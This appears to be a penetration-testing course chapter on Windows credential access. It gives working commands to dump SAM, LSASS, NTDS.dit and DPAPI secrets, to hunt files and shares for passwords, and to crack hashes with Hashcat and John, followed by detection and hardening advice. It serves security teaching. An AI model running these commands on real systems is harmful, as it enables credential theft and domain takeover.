---
title: "Credential Harvesting, Dumping & Offline Password Cracking"
description: "Complete credential access playbook: Windows SAM/SYSTEM/SECURITY/NTDS.dit, LSASS minidumps, DPAPI internals, file/share/manager hunting (Snaffler, gitleaks, keepass2john), Hashcat modes & rule/mask attacks, John the Ripper, detection, and hardening."
chapter: 7
phase: "Credential Access"
difficulty: "intermediate"
order: 7
tags: ["credentials", "lsass", "dpapi", "sam", "hashcat", "john", "snaffler", "mimikatz"]
relatedLinks:
  - label: "Why Attackers Love LSASS.exe"
    href: "/blog/lsass-deep-dive/"
  - label: "Active — HTB AD Walkthrough"
    href: "/labs/active/"
---

## Mental Model

Credentials are the primary currency of enterprise post-exploitation. Recovering reusable passwords, NTLM hashes, Kerberos tickets, or DPAPI keys unlocks lateral movement, cross-domain trust traversal, and SaaS/cloud access **without firing noisy software exploits**.

---

## 1. Windows Credential Stores & Extraction Internals

| Store | Privilege Required | Contents | Primary Tools |
|---|---|---|---|
| **SAM + SYSTEM Hives** | `SYSTEM` / Local Admin / `SeBackupPrivilege` | Local account NTLM hashes (BootKey in `SYSTEM` decrypts `SAM`) | `reg save`, `impacket-secretsdump` |
| **SECURITY Hive** | `SYSTEM` / Local Admin | LSA Secrets, service passwords, DCC2 cached domain logins | `reg save`, `impacket-secretsdump` |
| **LSASS Memory** | `SYSTEM` / `SeDebugPrivilege` (non-PPL) | NTLM hashes, Kerberos TGT/TGS, WDigest cleartext (if enabled) | `mimikatz`, `comsvcs.dll`, `pypykatz` (see [LSASS deep dive](/blog/lsass-deep-dive/)) |
| **DPAPI / Vault / Browsers** | User password/hash or Domain `PVK` | Saved Chrome/Edge creds, Credential Manager, Wi-Fi/RDP creds | `SharpDPAPI`, `Seatbelt`, `mimikatz dpapi::` |
| **NTDS.dit** | Domain Admin / `DCSync` / `SeBackupPrivilege` | **Every** password hash & history in the AD domain | `impacket-secretsdump`, `ntdsutil`, `diskshadow` |

### A. Registry Hive Extraction (Offline Parse — Lowest Noise)

```cmd
# On Windows target (Admin / SYSTEM / SeBackupPrivilege)
reg save HKLM\SAM C:\Temp\sam.save
reg save HKLM\SYSTEM C:\Temp\system.save
reg save HKLM\SECURITY C:\Temp\security.save
```

```bash
# Offline parse on attacker Linux host (zero Mimikatz on target!)
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL

# Remote extraction over SMB/RPC using admin credentials
impacket-secretsdump '<DOMAIN>/<USER>:<PASS>'@<TARGET_IP>
nxc smb <TARGET_IP> -u '<USER>' -p '<PASS>' --sam --lsa

# DCSync (requires DS-Replication-Get-Changes + DS-Replication-Get-Changes-All)
impacket-secretsdump -just-dc-ntlm '<DOMAIN>/<USER>:<PASS>'@<DC_IP>
impacket-secretsdump -just-dc-user krbtgt '<DOMAIN>/<USER>:<PASS>'@<DC_IP>
```

### B. LSASS Memory Dumping (Lab / Authorized Context)

```cmd
# Native signed DLL minidump (comsvcs.dll — heavily alerted by modern EDR)
tasklist /fi "imagename eq lsass.exe"
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <LSASS_PID> C:\Temp\lsass.dmp full
```

```bash
# Parse minidump offline on Linux with pypykatz
pypykatz lsa minidump lsass.dmp
```

> **OPSEC:** Direct `OpenProcess(PROCESS_VM_READ)` against `lsass.exe` triggers **Sysmon Event ID `10`** and fails outright when **RunAsPPL** or **Credential Guard (`VTL1`)** is active. Always inspect protection status first.

### C. DPAPI & Browser Credentials

Windows protects user secrets with **DPAPI** (`Data Protection API`), encrypting blobs with a per-user MasterKey (derived from the user's password hash or the **domain DPAPI backup key `PVK`**).

```cmd
# Dump domain DPAPI backup key (requires Domain Admin)
SharpDPAPI.exe backupkey /server:<DC_FQDN> /file:dpapi.pvk

# Decrypt all user Credential Manager & Chrome blobs offline
SharpDPAPI.exe credentials /pvk:dpapi.pvk
SharpChrome.exe logins /pvk:dpapi.pvk
```

---

## 2. Credential Hunting: Files, Shares, Managers & Traffic

```powershell
# PowerShell recursive search for password-bearing config files
findstr /si "password" *.txt *.xml *.ini *.config *.ps1 *.bat 2>nul
Get-ChildItem -Path C:\ -Include *.kdbx,*.ovpn,*.pfx,*.key,unattend.xml -Recurse -ErrorAction SilentlyContinue
Get-PSReadlineOption | Select-Object -ExpandProperty HistorySavePath
```

- **SMB Shares:** Run **`Snaffler.exe -s -o snaffler.log`** (Windows) or **`nxc smb <DC_IP> -u u -p p -M spider_plus`** (Linux) to discover `.kdbx` KeePass vaults, `Groups.xml`, VPN configs, SSH keys, and SQL backups.
- **Git Repositories:** `gitleaks detect --source . -v` or `trufflehog git file://.` to find secrets committed in git history.
- **Network Captures:** Inspect authorized `.pcap` files with `tshark` / Wireshark for cleartext **HTTP Basic**, **FTP**, **Telnet**, **SNMP**, **SMTP**, **LDAP simple bind**, or **Net-NTLMv2** handshakes.

---

## 3. Offline Password Cracking (`Hashcat` & `John the Ripper`)

### Essential Hashcat Mode Reference

| Mode (`-m`) | Hash Format | Typical Source |
|---|---|---|
| **`1000`** | NTLM | `SAM`, `NTDS.dit`, `secretsdump` |
| **`2100`** | DCC2 (`mscache2`) | `SECURITY` hive (slow PBKDF2!) |
| **`5600`** | Net-NTLMv2 | `Responder`, `Inveigh`, SMB coercion |
| **`13100`** | Kerberos TGS-REP (`etype 23`, RC4) | Kerberoasting |
| **`19700`** | Kerberos TGS-REP (`etype 18`, AES-256) | Kerberoasting (modern AES) |
| **`18200`** | Kerberos AS-REP (`etype 23`) | AS-REP Roasting |
| **`13400`** | KeePass 1/2 (`.kdbx`) | `keepass2john` |
| **`1800`** | Linux `sha512crypt` (`$6$`) | `/etc/shadow` |

### Cracking Workflows & Flag Breakdown

```bash
# 1. Straight wordlist attack (-O enables optimized kernels for faster speed on short passwords)
hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt -O

# 2. Rule-based mutation attack (Best64 / dive / OneRuleToRuleThemAll)
hashcat -m 5600 ntlmv2.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# 3. Targeted mask attack (-a 3: e.g., capitalized season + 4 digits + symbol)
hashcat -m 1000 ntlm.txt -a 3 'Summer?d?d?d?d!'

# 4. Show previously cracked hashes from potfile
hashcat -m 1000 ntlm.txt --show

# 5. John the Ripper (archives, KeePass databases & SSH private keys)
keepass2john vault.kdbx > keepass.hash && john --wordlist=/usr/share/wordlists/rockyou.txt keepass.hash
ssh2john id_rsa > ssh.hash && john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash
zip2john backup.zip > zip.hash && john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
```

---

## 4. Detection, Hardening & References

- Enable **Credential Guard (`VTL1`)** and **LSASS `RunAsPPL = 1`**; keep **WDigest `UseLogonCredential = 0`**.
- Monitor **Sysmon Event ID `10`** targeting `lsass.exe` (`0x1010`, `0x1410`, `0x1F3FFF`), Windows **`4662`** (`DCSync` replication GUIDs), and **`4656`/`4663`** on `SAM`/`SECURITY`.
- Enforce 14+ char passphrases, rotate `krbtgt` twice after suspected compromise, and audit SMB shares continuously with Snaffler-style rules.

- Microsoft Learn — [Configuring Additional LSA Protection (`RunAsPPL`)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- Hashcat Wiki — [Hashcat Example Hashes & Modes](https://hashcat.net/wiki/doku.php?id=example_hashes)
- MITRE ATT&CK — [T1003: OS Credential Dumping](https://attack.mitre.org/techniques/T1003/) & [T1110.002: Password Cracking](https://attack.mitre.org/techniques/T1110/002/)
